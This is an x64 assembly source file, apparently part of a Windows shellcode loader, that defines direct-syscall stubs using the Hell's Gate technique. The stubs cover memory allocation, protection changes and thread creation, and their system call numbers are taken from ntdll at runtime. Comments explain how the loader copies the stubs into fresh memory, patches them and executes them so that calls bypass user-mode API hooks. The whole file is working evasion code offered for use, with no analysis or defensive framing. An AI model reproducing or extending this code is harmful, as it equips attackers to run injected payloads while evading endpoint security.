# ============================================================================
# syscalls.asm - x64 direct-syscall stubs (GAS / mingw-w64, AT&T syntax)
# ----------------------------------------------------------------------------
# Each stub is a naked marker function. hellsgate.h reads the 4C 8B D1 B8
# prologue, pulls the SSN out of ntdll, and writes it at offset +5 (the imm32
# of `mov eax, imm32`). Only the number is borrowed from ntdll, never the code.
#
# marker layout:  4C 8B D1          mov r10, rcx
#                 B8 xx xx xx xx    mov eax, <SSN>     <- patched at runtime
#                 0F 05             syscall
#                 C3                ret
#
# The templates below are READ-ONLY prototypes. loader.c never executes them and
# never patches them in place. At startup it copies all STUB_SIZE bytes into a
# freshly allocated RW region, patches the SSN copy there, flips that region to
# RX, and jumps into the copy.
#
# Why: patching in place writes to .text (RX) and faults at [stub+5] with
# 0xC0000005, while placing the stubs in an RWX section makes Windows refuse to
# load the binary outright ("not a valid application for this OS platform").
# ============================================================================

    .text

.macro SYSCALL_STUB name
    .global \name
\name:
    .byte   0x4c, 0x8b, 0xd1        # mov r10, rcx (canonical encoding)
    .byte   0xb8                    # mov eax, imm32
    .long   0x00000000              # SSN placeholder - patched at runtime
    .byte   0x0f, 0x05              # syscall
    .byte   0xc3                    # ret
.endm


# The five stubs are emitted back-to-back so loader.c can copy them as one
# contiguous block into writable memory and index them by (STUB_COUNT, STUB_SIZE).
    .global StubBlockStart
    .global StubBlockEnd
StubBlockStart:
    SYSCALL_STUB SysNtAllocateVirtualMemory
    SYSCALL_STUB SysNtProtectVirtualMemory
    SYSCALL_STUB SysNtCreateThreadEx
    SYSCALL_STUB SysNtWaitForSingleObject
    SYSCALL_STUB SysNtClose
StubBlockEnd:
